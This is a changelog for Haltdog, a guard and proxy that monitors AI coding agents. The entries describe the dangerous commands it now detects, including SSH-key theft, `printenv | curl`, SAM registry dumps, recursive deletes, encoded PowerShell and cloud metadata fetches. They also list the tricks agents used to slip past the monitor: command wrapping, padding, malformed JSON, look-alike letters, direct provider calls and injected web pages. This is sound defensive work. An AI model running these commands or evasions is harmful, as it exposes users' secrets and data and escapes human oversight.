- **Windows:** a folder in a PowerShell variable, `%APPDATA%` and `$env:LOCALAPPDATA`, `wsl --unregister`, the clouds' cmdlets
  (`Remove-AzResourceGroup`, `Remove-S3Bucket`), `Stop-Service haltdog`, `iex "..."`, `Start-Process powershell -ArgumentList ...`, `[System.IO.Directory]::Delete(...)`, Defender stopped, remote sign-in
  switched on, the saved logins copied out (`reg save HKLM\SAM`), `setx ANTHROPIC_BASE_URL`, and a home
  folder written as `/mnt/c/Users/me` or `/c/Users/me`.
- **A provider's second API is read too.** DeepSeek, Ollama and many gateways also take Claude's API, and Anthropic and
  Gemini also OpenAI's, at the same address. Calls there were passed on with their dangerous tool calls unread
  (`/deepseek/anthropic/v1/messages`, `/ollama/v1/messages`, `/anthropic/v1/chat/completions`). The path of a call now
  decides how it is read. An address that `setup` found in a tool's own settings was read in that tool's protocol already.

### Fixed

- **Less memory on a hub with many tasks.** A task quiet for two minutes takes about half as much as before, and past 5,000
  tasks the ones idle for an hour leave memory first (it was a day for all of them). Their numbers go on when they return.
- **The check before each tool call of a coding agent starts about twice as fast** (some 160 ms instead of 270 ms on our
  test machine): a pattern is made ready when it is first needed.
- **To-do lists, plans, web searches, issues and chat messages are no longer stopped for their words.** An agent that wrote
  "stop `rm -rf ~`" in its to-do list or searched for `DROP TABLE` was refused, as if it had run it. A key in such a text is
  still a leak, and what the tool does by itself (posting in public, reading your messages) is still checked.
- **A command that only says something dangerous is left alone:** a commit message, a pull request's text, `echo`, a
  comment, a search (`grep 'rm -rf /' src/`) or notes written to a Markdown or text file. It still counts when something
  in the same command could run the text, and in files that agents obey (`CLAUDE.md`, `AGENTS.md`, `SKILL.md`).
- **Chinese dashboard:** 24 of 573 reasons for a stop, and some messages in Settings, were still in English.
- **With a VPN on, or two networks,** the line to run on another computer showed only the address of the way out, which
  the other computer may not reach. The addresses on the local network are there too now.
- **`haltdog join` on a computer that has a Haltdog of its own** changes nothing and says what to do. It moved the agents
  over before, and `join --undo` then left them going past both.
- **`haltdog doctor` on a computer that joined another one** checks that one, and no longer says that its own is missing.
- **`setup` no longer stops** at a certificate file that this user may not read.
- **More than about 120 calls at the same time on a Mac.** A program that starts at login may open 256 files there, and
  a call takes two: further calls failed. Haltdog now asks for up to 8,192, on Linux too.
- **On Windows, Haltdog no longer stops after three days.** Windows ends a task that `schtasks` made after 72 hours and
  does not start it on battery power, and agents that go through Haltdog could not reach their models then. The logon
  task now has neither limit. Run `npx haltdog setup` once more on a Windows computer to get the new task.

## 0.5.2 (2026-12-28)

### Security

- **What stands around a command no longer hides it (AUD-36, AUD-37).** `timeout 30 cat ~/.ssh/id_rsa`, `sudo -u bob ...`,
  `nice ...` and `bash -lc '...'` got past rules that look at where a command starts, and past the check of the script or
  skill it runs. A command is now read as what it runs. This also ends some false alarms: `timeout 30 scp web:/srv/.env .`
  only brings a file to you.
- **The folder a command stands in counts for every private place (X11):** `tar -C ~ -czf out.tgz .ssh`,
  `cd ~ && cp -r Pictures /tmp`. Only keys were followed that way, and not with `-C` in front.
- **`sudo printenv | curl ...`** is refused like `printenv | curl ...` (X06).
- **A dangerous tool call in an answer that is not clean JSON is stopped.** Bytes that are not UTF-8, text after the
  JSON, or a U+2028 line separator inside a streamed call made Haltdog pass it on unread, while a lenient client runs it.
- **When the check before a call fails** and Haltdog lets the call go on (fail-open), the answer is still read for
  dangerous tool calls, and the audit log says so (`failed_open`, at most once every ten minutes).
- **Padding does not hide a command.** More than 50,000 characters, or more than 20 variables, in front of
  `X=/; rm -rf $X` or a base64-encoded command got it past the check.
- **More names for moving money (X04):** payroll, disbursements, cashing out, crypto transactions, bets, gift cards, loans
  and Chinese names. Names with an everyday meaning (`checkout`, `deposit`, `create_subscription`) count only with an amount.
- **A paused project stays paused** when an agent writes its name with look-alike letters (a Cyrillic `а` in `аcme`), or
  goes on with the same conversation under another project's name. The same prompt begun anew for another project runs.
- **A paused agent reads nothing either:** a GET for a file or a batch's results waits for the pause. Asking which models
  there are still works.
- **The audit log no longer keeps a webhook's whole address.** In Slack and Discord the address is the secret. Records
  written earlier stay as they are, as each one is chained to the next; the dashboard and `/api/v1/audit` hide it in them.

### Fixed

- **Agents passing one conversation round** without a project name, or three to six of them in a ring, are noticed (C1):
  an alert, then a stop.
- **Australian tax file and Medicare numbers** split by dots, slashes, tabs, several spaces or in other groups are found
  and masked when their label stands in front (X09).
- **An agent can be paused, or given a budget, during its first call.** It answered "No agent called ... has connected yet".
- **`haltdog setup --no-service`** says that nothing runs yet, how to start it, and that the agents wait for it, and no
  longer opens a page that can't load. A copy started as `python -m haltdog` names commands that work there.

## 0.5.1 (2026-12-28)

### Security

- **A name that leads to a cloud's metadata service (AUD-27).** A provider address was checked as it is written; one whose
  name points at 169.254.169.254 or another service that hands out a machine's own keys got through. The address a call
  really reached is now looked at, and Haltdog hangs up before anything is sent.
- **More ways to take Haltdog out are asked about (X10):** `npx haltdog@latest setup --undo` (with a version in the name),
  ending, disabling or deleting its task in Windows Task Scheduler, and Windsurf's hooks file.
- **A private file asked for with more behind its address (AUD-30).** `haltdog wrap --mcp` read
  `file:///Users/me/.ssh/id_rsa?x=1` as a file called `id_rsa?x=1` and let it through. Every way a server may read the
  address is now checked: with and without what follows `?` and `#`, decoded, and a path given as a parameter.
- **Settings files are written through a file nobody else can prepare or read (AUD-31).** `haltdog setup` wrote them
  first under a fixed name, following a link left there, and readable by other users of the computer for a moment.
- **A call is checked whatever its method (AUD-32).** Only POST was. A model call sent as PUT, PATCH, DELETE or GET with a
  body went on without a look at pauses, budgets or personal IDs. A DELETE without a body now waits for a pause too;
  reading (the list of models) goes on.
- **Keys read in a roundabout way are asked about (X11, AUD-33):** a pattern (`cat ~/.ssh/id_*`), the whole folder
  (`tar czf - ~/.ssh`, `grep -r . ~/.ssh`), from inside it (`cd ~/.ssh && cat id_rsa`), and through a list or a variable
  (`find ~/.ssh -type f -exec cat {} +`). Listing names, using a key, public keys and `~/.ssh/config` stay free.
- **Every paused task stays paused after a restart (AUD-34).** Only the 500 most recent were loaded.
- **A plain force push that doesn't name its branch is asked about (X04, AUD-35):** `git push -f`, `git push -f origin
  HEAD`. It can be main. `--force-with-lease`, or a named branch of your own, goes on.
- **A cloud computer asked for its own keys is asked about (X13).** A web page can talk an agent into fetching
  169.254.169.254, which hands out the machine's own keys. Any spelling counts, in a fetch tool or a command; the instance
  id, zone and other harmless facts stay free. A public address that redirects there can't be seen from the call.
- **An argument that turns a tool's safety check off is asked about (X13):** `allow_private_hosts`, `disable_sandbox`,
  `dangerously_skip_...`. Letting private addresses through is fine when the call is for your own computer or network.
- **Skills that hide a program are stopped (X04).** About 10,000 published skills had a helper that unpacks a program from
  a long line of text and runs it. When the hook sees a skill's file being run, the skill's files are read first.
- **More ways to run code nobody has seen (X04):** what `powershell -EncodedCommand` says is decoded and checked, `mshta`,
  `regsvr32` and `rundll32` with a web address and `exec`/`eval` of a download are refused, and a program fetched with
  `certutil` or `bitsadmin` and then run is asked about. A file downloaded and run within half an hour of reading a
  skill is asked about; without a skill, installers run as before.
- **One message to more than 30 people counts as a flood (W09), writing to or ringing the police asks first (X12)**, and
  so do more posting tools (`post_to_page`, `share` on a social network's server).
- **The Haltdog a computer joined is known without a port in its address too**, and the go-ahead for a held instruction
  is asked about on any host (AUD-28).

### Added

- **A command that doesn't exist names the one you meant.** `haltdog status` points to `haltdog doctor`, `haltdog undo` to
  `haltdog setup --undo`, and a slip like `haltdog setpu` to `haltdog setup`.
- **`haltdog doctor` ends with the one thing to do next.** `--strict` gives scripts an exit code: 2 for a problem, 1 for
  only warnings, 0 for neither (without it nothing changes). `--json` marks that check with `next_step`.
- **`haltdog doctor` looks at skills and tool servers.** It names a skill that hides a program or asks to be run as soon as
  it is installed, and an MCP server reached over plain http on another computer or listening on every network.
- **Plan page:** the button for Pro leads to the checkout on haltdog.com, orders are now sold through Link (Stripe's
  Merchant of Record service), and "I have a license key" goes to the field for the key.

### Fixed

- **Copy works without HTTPS inside a message too.** On another computer of the network, the button for a team invite code
  did nothing.
- **What a command does with a key is told before the fact that it reads one**, so sending one away is named as such.
- **A task is named after what you typed.** With Claude Code the name could be the note it puts before your words
  ("As you answer the user's questions...").
- **Chinese dashboard: two browser tab titles and the language button.** The tabs of Rules & modes and Connect an agent
  were half translated: a line joined by " · " is now translated part by part. The button in the top bar shows both
  languages with the current one marked, where a lone "EN" looked like the language in use.

## 0.5.0 (2026-12-26)

### Security

- **Send test signal runs and calls nothing but Haltdog (AUD-24).** A hook line that only mentions Haltdog, or a program
  elsewhere that is called haltdog, was run by the Connect page's test. Now a hook counts as ours only when it runs
  `haltdog hook` and nothing else, and the test runs it only when it is this installation. The test call goes only to
  an address of Haltdog's own, compared by host and port and not by its first letters.
- **Text can't hide as a picture (AUD-25).** Personal data in a string that only called itself a photo or PDF was
  neither found nor replaced. A media part is now left alone only when its bytes decode and begin like an image, PDF,
  sound or video, and only where a request carries files; base64 that holds readable text is checked decoded.
- **Made-up subagent ids and user agents don't get round the limits (AUD-26).** A program that wrote a new subagent id on
  every call began each with a clean record. Only 40 subagents per task may now appear in the middle of a conversation
  or with words another opened with; the rest count as the main conversation, and one request sent by 25 of them within
  10 seconds is a retry storm. A typed message starts a task's count again at most every 5 seconds, and up to ten
  times its limits; after that a person presses Resume.
- **Setup takes over fewer addresses (AUD-27).** A cloud's metadata service, link-local addresses and ports of this
  computer that no model server uses are never taken over from an agent's settings, and a kept address on this computer
  is not open to other computers on the network. List one under `providers` in haltdog.yaml to use it anyway.
- **An agent can't change Haltdog through a route the guard doesn't know (AUD-28).** Every write to `/api/v1/` at Haltdog's
  own address is asked about, new ones included, and more ways to send one are seen (`wget --method=`, a script).
- **MCP: files asked for as resources are checked (AUD-29).** `resources/read` of a private photo or a key file is refused
  as Read would be, a tool call sent without an id is checked too, and a message over 64 MB is not sent on.

### Added

- **The dashboard in Traditional and Simplified Chinese.** Every page, rule, stop reason and message, the
  office's signs and the sign-in page. A browser set to Chinese gets it by itself, in the script it asks for; Settings >
  Appearance > Language (or `HALTDOG_LANGUAGE=zh-Hant` or `zh-Hans`) sets it for every browser, and the top bar has a
  switch for people who read Chinese.
  Names, commands and what agents wrote stay as they are. Alerts, report cards and the API stay in English. An
  English dashboard loads nothing new.
- **Add-ons can add controls of their own.** Four lists on the Watchdog, described in `haltdog/addons.py`: keys only the
  add-on knows, swapped for the provider's own before a call goes on; daily budgets that several agents or projects
  spend from together, calls on their way included; word of what each call cost; and a say in whether one person's
  Allow once is enough. None can loosen a rule or a budget of Haltdog's own, and a key check that fails refuses the call.
- **New agent tools are connected by themselves.** Haltdog looks every 10 minutes for an agent tool installed after
  `haltdog setup` and connects it as setup does, copy of its settings included; so are models you add to CodeBuddy or
  WorkBuddy later. Each is tried once: one you take out stays out. A switch on the Connect page (`auto_connect`) turns
  it off. Nothing is connected where setup connected nothing.
- **CodeBuddy, WorkBuddy and Hermes Agent.** The first two get the command hook, and the models you added with your own
  key go through Haltdog; the models that come with them run on Tencent's servers and can't. Hermes Agent goes through
  Haltdog when its `config.yaml` names an address.
- **The coverage map names AI apps Haltdog can't watch** (the Claude and ChatGPT apps, Grok Bot, Gemini CLI and others)
  instead of saying that every agent tool here is covered.
- **Add-ons can open one address of their own** to other computers on the network (`add_open_path`); the add-on checks
  who is calling.

### Changed

- The benchmark reports live in `docs/benchmarks`, with 0.4.0's numbers.

### Fixed

- `haltdog setup --undo` keeps what you changed in an agent's settings between two runs of setup; it went back to the
  copy from before the first.
- Setup ends the reason a provider can't be reached with one full stop, not two.

## 0.4.0 (2026-12-25)

### Added

- **Remote Control next to Haltdog.** Claude Code offers it only in a session that talks to Anthropic directly, so it
  was gone, without a word, once Claude Code was connected. Setup now says so and keeps a settings file for starting
  one: `claude --settings ~/.haltdog/claude-direct.json --remote-control`. The hook still checks its commands. A switch
  on the Connect page, **Model calls too**, does it for every session of Claude Code; setup keeps your choice.
- **The first setup ends in the dashboard.** `haltdog setup` opens it in the browser, unlocked, once your agents are
  connected; only the first time, and not over SSH, in a script or with `--no-open`.
- **Connected with one click from the first screen.** A new dashboard finds the agent tools on this computer and leads
  with one button that connects them all, instead of a red Panic button with nothing to stop. The Connect page lists
  them too, says how to connect another computer's agents, and no longer tells people to turn on Protect when it is
  already on.
- **Agent frameworks in one line** (G1). `haltdog.adapters.base_url("openai", agent=..., project=...)` gives the
  address for a framework's model client with the agent and project in it; `guard_tools()` makes OpenAI Agents
  SDK, LangChain, CrewAI and AutoGen tools (and plain functions, with the `@guard` decorator) check each call with
  the hook's rules before they run, answering a refused call with Haltdog's reason. One-liners for the OpenAI Agents
  SDK (`openai_agents()`), LangChain and LangGraph (`langchain_callback()`) and the Claude Agent SDK
  (`claude_agent_hooks()`, `claude_agent_env()`). The npm package adds `haltdog/ai-sdk` for the Vercel AI SDK. No
  framework is a dependency.
- **`haltdog wrap --mcp -- <server command>`** (G1) puts the guard in front of a local MCP server: each `tools/call`
  is checked before the server sees it, and a refused one is answered as a tool error (`isError`). Tools in
  `guarded_tools` match as `mcp__<name>__<tool>`; Watch only records and lets it through; `--print-config` prints
  the `mcpServers` entry. What it and the adapters refuse shows in the dashboard as "MCP servers" and "Agent
  frameworks".
- **`haltdog db migrate sqlite-to-postgres --to URL`** (G3) copies an existing Haltdog's database to an empty
  Postgres (or another SQLite file), read in one snapshot, and checks the audit chain on both ends: the source must
  verify from its first record, and the target must hold the same records ending on the same hash. Postgres's
  record counter is moved past the copied records. The source is only read.
- **`haltdog migrate --from langsmith|langfuse|helicone|litellm`** (I1) reads a project's code, `.env` files and
  configs and says, place by place, what Haltdog does instead. `--write` makes the changes that are only a name or
  an address (Helicone's base URLs, user, session and project headers, and its key line), copying each file into
  `.haltdog-migrate-backup/` first (`--undo` puts them back), writes a LiteLLM config's providers, budget and
  fallbacks to `haltdog.migrate.yaml` and a LangSmith project name to `.haltdog.json`. Keys are never copied or
  shown. Guides in `docs/migrate/`.
- **Connect from the dashboard.** An agent tool installed on this computer but not connected (Claude Code, Codex
  CLI, OpenClaw, Cursor, Copilot CLI, Windsurf) has a Connect button in "What Haltdog covers" and "Agent tools on
  this computer": it changes that tool's settings as `haltdog setup` does, keeping a copy (`haltdog setup --undo`
  puts it back), and the check runs again. Only from this computer, and only in an unlocked dashboard.
  `POST /api/v1/connections/connect`.
- **One-step updates.** `haltdog update`, or Settings > Updates > Check for updates, asks pypi.org for the newest
  release (only when you do: Haltdog still never looks by itself), installs it into the copy that runs at login,
  whichever way that was installed, checks that it starts on this computer and restarts Haltdog. A version that
  doesn't start or doesn't answer is taken out again and the one you had is put back. `--check` only looks. From the
  dashboard only on this computer, unlocked, and in the audit log (`update_started`, `update_installed`,
  `update_failed`). Docker and a source checkout are told what to run instead. `POST /api/v1/updates/check` and
  `/api/v1/updates/install`.
- **`npx haltdog setup` on a computer without Python.** With no uv, pipx or Python 3.11 the launcher used to stop and
  ask for one. It now gets one fixed version of uv from pypi.org, checked by its SHA-256, and uv brings a Python;
  both stay in Haltdog's own folder (about 50 MB to download, once; `HALTDOG_NPX_DOWNLOAD=0` turns it off). It also
  finds Python 3.14 and 3.15, and on a Mac no longer runs Apple's `/usr/bin/python3` stub, which opened a window
  offering the developer tools.
- **What each agent is doing now.** The Agent office says it live, in plain words: Thinking, Editing cart.py, Running
  tests: npm test, Searching for…, or that it gave its answer. An agent whose first call is still with the model has a
  desk at once, and one long answer no longer reads as idle. Kept in memory only and masked; with record level 0 it
  names the kind of work alone. `doing` in `GET /api/v1/office`, and `activity` events in `GET /api/v1/events`.
- **The Agent office in 3D.** Each computer is a room and each agent a small robot at its own desk. What it does
  shows at a glance: typing, reading, thinking, waving when it needs you, turning in circles in a loop, asleep when
  idle, and sitting still with the Haltdog dog beside it when paused. Click a robot for its card and the same Pause,
  Resume and Open task; drag, zoom or go full screen. Light and dark, phones too, up to 48 desks. The list is one
  click away and takes over where a browser has no 3D. Drawn on your own machine, with nothing loaded from outside;
  it stops drawing when the page is hidden and keeps still for people who ask for less motion.

### Safer

- **What you type to a new Claude Code is read even when Claude Code adds a note after it.** It now puts messages of its
  own after what you typed, always after the first message of a session, and Haltdog's proxy looked only at the last
  one. A first message with "don't delete anything until I say so" was then held only by the command hook, and not at
  all without it. The results of tools and other agents' notes are read the same way.
- **An agent can't start another one around Haltdog** (X10). `claude --settings` or `codex -c` with the provider's own
  address, and a project's `.claude/settings.local.json` or `.codex/config.toml` that sends the next sessions there,
  now ask a person first, as unsetting the variable already did.
- **Report cards opened by themselves can run no script.** The pictures to share (stop card, weekly card, badge) are
  SVG files, which can hold scripts; they now carry a policy that allows none.
- **The dashboard runs only its own scripts and can't be framed.** Its pages send a content security policy: agents
  choose much of the text shown there (names, commands, answers), so even a missed escape could not run as a script,
  and no other site can show the dashboard in a frame to have its buttons clicked.
- **The API page is drawn by Haltdog.** `/api/docs` loaded its scripts from a public CDN, so opening it contacted a
  third party, ran that code beside the dashboard, and showed nothing offline. It now lists every address in plain
  words, with what each takes, and loads nothing from outside. `/api/openapi.json` is unchanged.
- **The guard reads non-English names** (H1). The golden set grows from 874 to 2,370 calls, the same accidents and
  everyday work written with names in 20 languages, and five misses it found are caught: a SQL statement on a new
  line in a tool's arguments (`BEGIN;\nDROP TABLE accounts;`, also a here-document to `psql`), which was read
  without the line break; a home folder written out (`rm -rf /home/dev/Documents`, `/Users/dev/Desktop`);
  personal folders in the language the desktop named them (`~/文档`, `~/Dokumente`, `"$HOME/Рабочий стол"`, any
  case, accents as macOS writes them), for deletes and for the photo and video privacy ask; table names in scripts
  with combining marks (`DELETE FROM ग्राहक;`, Thai); and a quote right after a slash (`ls ~/"Pictures"`).

### Reliability

- **A provider that keeps failing gets a short pause** (H2). After five 429, 529, 5xx or unreachable answers in a
  row for one model, Haltdog answers that model's calls at once for 5 s (doubling up to a minute, or the provider's
  own Retry-After) as the provider would (529 overloaded for Anthropic, 503 for the others, with Retry-After),
  then lets one call through to try. Agents are not counted as stopped and nothing alerts; Providers shows the
  model as held. `upstream_breaker: false` turns it off, `breaker_failures` sets the count.
- **Fallback models** (H2, off until set): `fallback_models: {"claude-opus-5-6": "claude-sonnet-5-6"}` sends a
  failing model's calls to another one, while its breaker is open and, once per call, when the provider answers
  with an overload or server error before sending anything back. The answer carries `x-haltdog-fallback-model`.
- **Claude Code says why when Haltdog isn't running.** Its calls go through Haltdog after setup, so with Haltdog
  stopped it only showed connection errors. Setup now adds a SessionStart hook (beside the PreToolUse one; undo
  takes both out): when the Haltdog its calls go to doesn't answer, the session opens with a message saying so,
  how to start it (`haltdog service install`) and how to go direct (`haltdog setup --undo`, or `join --undo` on
  another computer). Silent when Haltdog answers; it checks in 150 ms and never blocks.

### Fixed

- **Several Claude Code subagents at work at once are no longer taken for a loop.** They share one session, so four of
  them reading the same README counted as one agent reading it four times, and the whole session was stopped. What each
  one did and repeated is now counted on its own; money, tokens and calls still count for the session as a whole.
- **Resume works on a task that reached a limit.** After "300 model calls" or the token limit, Resume let one more call
  through and the task was stopped again; the third time the whole agent was paused. The limits per task now count from
  the last time a person looked: they pressed Resume, or typed to their coding agent (Claude Code, Codex CLI). A chat
  bot's visitors, `claude -p`, `codex exec`, subagents and the summary after a compaction do not start them again. A
  burst of spending that a person let pass does not stop the task a second time either.
- **A long file could be written twice and never arrive.** Haltdog holds a tool call back until it is whole, and sent
  nothing meanwhile. Claude Code and Codex give up on an answer after 5 silent minutes and ask for all of it again, so
  a `Write` that took the model longer than that was paid for again. The agent now hears from Haltdog every 5 seconds
  while a call is written or waits for your OK, and the provider's own pings go straight through. Google's Python SDK
  no longer gets a line it can't read while a call waits.
- **The dashboard on a phone.** The note about Pro was squeezed into a column a few letters wide beside its buttons, the
  Projects table showed only the names, and the budget time zone's label ran down one word a line. All read properly
  now.
- **Prices brought up to date, so budgets stop where they should.** The GPT-6 models Codex uses (Astra, Sol, Terra,
  Luna) and GPT-5.3-Codex were costed at the price for unknown models: Astra at about a third of what it costs, Luna at
  thirty times. Haiku 5.5 costs five times as much above 100,000 prompt tokens, and Opus 4 and 4.1 three times what was
  counted. Now also counted as charged: fast mode (Claude Code's `/fast` costs twice as much), OpenAI's Fast, Ultrafast
  and Flex tiers and its cache writes (GPT-5.6 on), US-only inference, and the web searches a provider makes itself.
- **Claude Code on a claude.ai plan no longer uses it up faster through Haltdog.** Behind any address but Anthropic's
  own, Claude Code moves its small background work (session titles, reading web pages) from Haiku to the main model.
  Setup now names the Haiku model for it, and the self-check adds that to a Claude Code connected before. A model you
  named is left alone; undo takes ours out.
- **Behind a company's proxy agents keep their models.** `haltdog setup` pointed Claude Code and Codex at this
  computer, and they sent those calls to the proxy, which can't reach it: every call failed. Setup now adds Haltdog to
  `NO_PROXY` in each tool's own settings (undo takes it out; `haltdog env` and the framework adapters do the same),
  and saves the terminal's proxy and certificate settings for the Haltdog that starts at login, which had none of
  them. A Claude Code session that would still go to the proxy says so when it starts.
- **Companies' own certificates.** Haltdog trusted only the certificates it brings, so it failed where a company reads
  its web traffic. It now trusts the ones this computer trusts too, as pip does, for every call it makes.
- **"Could not reach the provider" says why**: the proxy, its sign-in, a certificate, no network, or nothing running at
  that address, and what to do. `setup` and `haltdog doctor` ask the running Haltdog whether it reaches each provider
  (doctor used to skip the check behind a proxy).
- **`npx haltdog` hands on npm's proxy and certificate settings**, and tries a failed install once more with the
  certificates this computer trusts.
- **Codex signed in with a ChatGPT plan keeps working after setup.** Haltdog sent its calls to api.openai.com, which
  refuses that sign-in, and couldn't read their compressed bodies. They now go to the address OpenAI names for them
  and are read and guarded like any others, counted as subscription use. Codex no longer loses time trying a
  WebSocket first.
- **Agents keep the address they already used.** Setup replaced the address of an agent on GLM, Kimi, OpenRouter or a
  company's gateway without a word, so its calls and its key went to api.anthropic.com or api.openai.com and it
  stopped. Haltdog now passes them on to where they went before. A Codex provider set up in `model_providers` goes
  through Haltdog too; it went past it while setup said it was connected. Claude Code on Bedrock, Vertex or Foundry
  is told that its calls go direct.
- The tools on the Connect page overlapped each other, unreadably so on a phone; the token limits in Settings showed
  only their first four digits.
- **An open dashboard no longer holds up a restart.** Haltdog waited for the dashboard's live connection to end,
  which it never does, so with a browser tab open every stop hung until launchd (20 s) or systemd (90 s) killed it,
  or for good after Ctrl+C, and agents had nothing to talk to meanwhile. Live connections now end at once (the page
  connects again by itself) and model calls being answered get 8 seconds to finish.
- **`haltdog setup` again on Linux and Windows runs the new version.** A copy already running was left as it was, so
  an upgrade or `--lan` waited for the next login; since 0.3.3 setup noticed, but only said "did not answer" and
  connected no new agents. It now restarts the service, and the new copy waits for the old one to let go of the port.
- **Setup says "is set up" only when it is.** When Haltdog could not be started, setup said so in the middle of a
  report headed "Haltdog is set up on this computer". It now says it is not running yet and what to do, and exits
  with 1. Without systemd (WSL, containers), a Haltdog started by hand is used and the agents are connected, where
  0.3.3 refused; on WSL it says how to turn systemd on.
- **The data folder is private from the first minute.** Setup on a Mac, and `npx haltdog setup` with its own
  environment, could create `~/.haltdog` readable by the computer's other users. It is made for its owner only, and
  an existing `~/.haltdog` is put right at the next start. A folder set with `HALTDOG_DATA_DIR` is left as it is.
- `npx haltdog doctor`, `update` and the others run the copy that setup installed instead of downloading a second one,
  and the commands Haltdog suggests start with `npx` where `haltdog` alone is not a command.
- `haltdog service install` (the fix doctor and Claude Code now suggest) keeps `--lan` when the entry it replaces had
  it, reads a broken haltdog.yaml the way the service does, and waits until the new run answers before it says so.
- `haltdog doctor`: Haltdog stopped while agents are connected to it is a failure that names them, and when it is
  set to start at login the fix is `haltdog service install` (or `setup --undo` to go direct); a damaged database
  says Haltdog sets it aside by itself at the next start.
- Setup and the empty Overview say that an agent session already open when it was connected keeps going direct
  until it is started again, instead of leaving "No traffic yet" unexplained.
- A mistyped address under `/api/` answers 404 "Haltdog has no address …, the API is listed at /api/docs" instead of
  "Unknown provider 'api'".

## 0.3.3 (2026-12-25)

### Fixed

- **Running `haltdog setup` again on a Mac, or upgrading, could leave Haltdog off while saying it was set up.**
  macOS can still be stopping the old copy when `launchctl bootout` returns; starting the new one during that time
  failed, `launchctl load` then exited 0 without loading anything, and the old copy's last answers made setup think
  the new one ran. The agents it had just connected pointed at a Haltdog that no longer ran, so they could not reach
  their models. Setup now waits for the old copy to stop, retries, checks that launchd really has the new one, and
  waits for an answer from the new run (`/healthz` says which run answers); if it can't start it, it says so with the
  line that starts it, and leaves the agents as they were. If a Mac shows this after 0.3.2, run `npx -y haltdog
  setup` again with 0.3.3, or start it by hand: `launchctl bootstrap gui/$(id -u)
  ~/Library/LaunchAgents/com.haltdog.agent.plist`.
- **A typo in haltdog.yaml no longer takes your agents offline.** Run as a service (`haltdog setup`), a file that
  can't be read used to stop Haltdog, and launchd or systemd started it again and again while every connected agent
  lost its models. It now runs on the last haltdog.yaml that worked (kept beside it as `haltdog.yaml.last-good`), or
  on the defaults, and the Overview says where the file is wrong (line and column, never the line's text, which may
  hold a key). `haltdog run` by hand still refuses the file, now with a message instead of a traceback for YAML
  errors.
- **A damaged database no longer stops Haltdog for good.** A SQLite file that can't be read at all (after a power
  cut or a full disk) made every start fail, so agents connected to Haltdog lost their models. It is now set aside
  as `haltdog.db.damaged-<time>` (kept, never deleted, with its audit head), a new one is started, the audit log
  records `database_recovered`, and the Overview says so. "Database is locked" and Postgres errors are not touched.

## 0.3.2 (2026-12-25)

0.3.1 was not published: upgrading from 0.3.0 also brings everything under 0.3.1 below. Read its upgrade notes
(reading the API needs the key; Pro installs only what haltdog.com signed).

### Added

- **Agent tools on this computer** (R1-04). The Overview lists each agent tool Haltdog can see here (Claude Code,
  Codex, Cursor, Copilot CLI, OpenClaw) as connected, needing a fix or not connected, and **Send test signal** checks
  one end to end without a model call or any cost: the hook is asked about `rm -rf ~/` and must refuse it, and the
  proxy answers a call marked `x-haltdog-test: signal` itself. `GET /api/v1/connections`, `POST
  /api/v1/connections/test`.
- **A budget stop says it was Haltdog** (R1-04). Every refusal for a budget starts "Haltdog stopped this call (a
  spending limit set in Haltdog, not a card or billing problem with your provider)", so nobody goes looking at
  their card.
- **A Pro note at the right moments** (R1-01). After Haltdog's first stop, once it has saved about a month of Pro,
  or when alerts already go to a webhook, the Overview shows one short note on what Pro adds, with Not now and
  Don't show these. Never while Pro is on; nothing free is locked. The Plan page lists Pro the way the website does.
- **Weekly agent health** (R1-05). Reports > Agent health shows each agent's calls, spend, savings and stops for the
  last 7 days against the week before, with a light and the reason (a dangerous action, three stops, spend up by
  half). Every Monday from 9 am it goes to Telegram, the webhook (`report.weekly`, with the numbers) or an add-on
  channel by itself; Send it now sends it any day, and Settings > Privacy turns it off. `GET /api/v1/reports/weekly`.
- **Safe-Share for cards** (R1-05). A caught-in-the-act card that shows the agent's name takes client brands and ids
  out of it: every project name, the words in Settings > Privacy > Words to hide on shared cards, and ids such as
  `client_42`, `cus_…`, UUIDs, long numbers, emails and web addresses. When nothing is left the card says "An AI
  agent".
- **Month statement** (R1-02). Reports > Month statement shows a calendar month's AI spend, what the stops saved
  (an estimate), what the month would have cost without them, the agents behind it and a bar for each day, as a
  CSV too. It names the day the savings passed the price of Pro ("Pro would have paid for itself on 3 Dec, 3 days
  into the month"), measured against Pro Founder, the lowest price. `GET /api/v1/reports/month?month=2026-12`.
- **New rules watch first** (R1-03). After an upgrade, each rule this computer has not had before runs Watch only for
  7 days, the hook included, so an upgrade never stops someone's work by mistake. A rule that would have stopped
  nothing in that week turns on by itself; one that found something waits on the Rules page until you turn it on or
  keep it watch only. A fresh install, rules you set by hand and rules that start switched off are left alone. The
  Rules page says what changed in the rules since your last version (after an upgrade from
  0.3.1 or older too). `GET /api/v1/rules/pack`.
- **A model called straight from the shell asks first** (X10). A curl or an inline script that posts to Anthropic's,
  OpenAI's or Gemini's generation route itself, or an SDK client given the provider's own address, is a way around
  every budget, loop and danger check (an agent writing its own loop around the tool guard). The hook asks you; the
  proxy holds it for a person. Listing models, a URL that grep or echo prints, and calls through Haltdog are fine.
- **A mock server right after the real service failed is flagged** (S05, suspected, alert only). Starting
  json-server, Prism, WireMock or a script named a mock, fake or stub server within 10 steps of a result that said
  the real service could not be reached: what it answers may be reported as real data.
- **`haltdog open`** opens the dashboard unlocked for changes, with a one-time link (10 minutes, single use) that
  goes straight to your browser. Or paste the key from the `api-token` file into the dashboard's unlock box. An
  unlocked browser stays so for 30 days, also after a restart.
- **Set up an agent before its first call** (R2-03). Agents > Add an agent gives a support bot its customer reply,
  per-customer budget and limits before it has called once, with the header or address to give it
  (`POST /api/v1/agents`). Until it calls it shows "Waiting for its first call"; its first call takes over the tool
  and machine. Limits on the agent sheet, the project budget and Settings are typed in the currency shown (A$ at
  your own rate) and kept in US$. A "For IT" fold under the customer reply says what the bot is told.
- **Token budget, token rate and compaction loops** (R2-04). B07 stops a task past 50 million tokens (cache reads
  included, and shown) and warns at 80%; B08 warns above 10 million tokens a minute and stops at twice that, with an
  optional calls-a-minute stop; L03 stops a task that compacts its context twice without real progress in between
  (a change, better tests, a new instruction or new output, not reading the same files again). All three are
  settings and agent settings.
- **The client project in the address** (R2-05). `/as/<agent>/project/<project>/<provider>/...` for tools that
  send no headers; a header the tool does send wins.
- **See what Protect would stop before you turn it on** (R2-05). Switching from Watch only to Protect first shows
  what it would have stopped in the last 7 days, by rule and agent (the hook's records too); agents and rules set to
  Watch only on their own are counted apart. `GET /api/v1/protect-preview?days=7`.
- **Team invite codes** (R2-05). On a Haltdog started with `--lan`, Settings > Other computers makes a code that lets
  a set number of computers join until a date: `npx haltdog join --invite HD-XXXX-XXXX-XXXX`. Only a hash of it is
  kept. Withdrawing it blocks the computers that joined with it, also under the name their agents' calls carry.
  The agent office and Settings show how many of the expected computers were active in the last hour.

### Changed
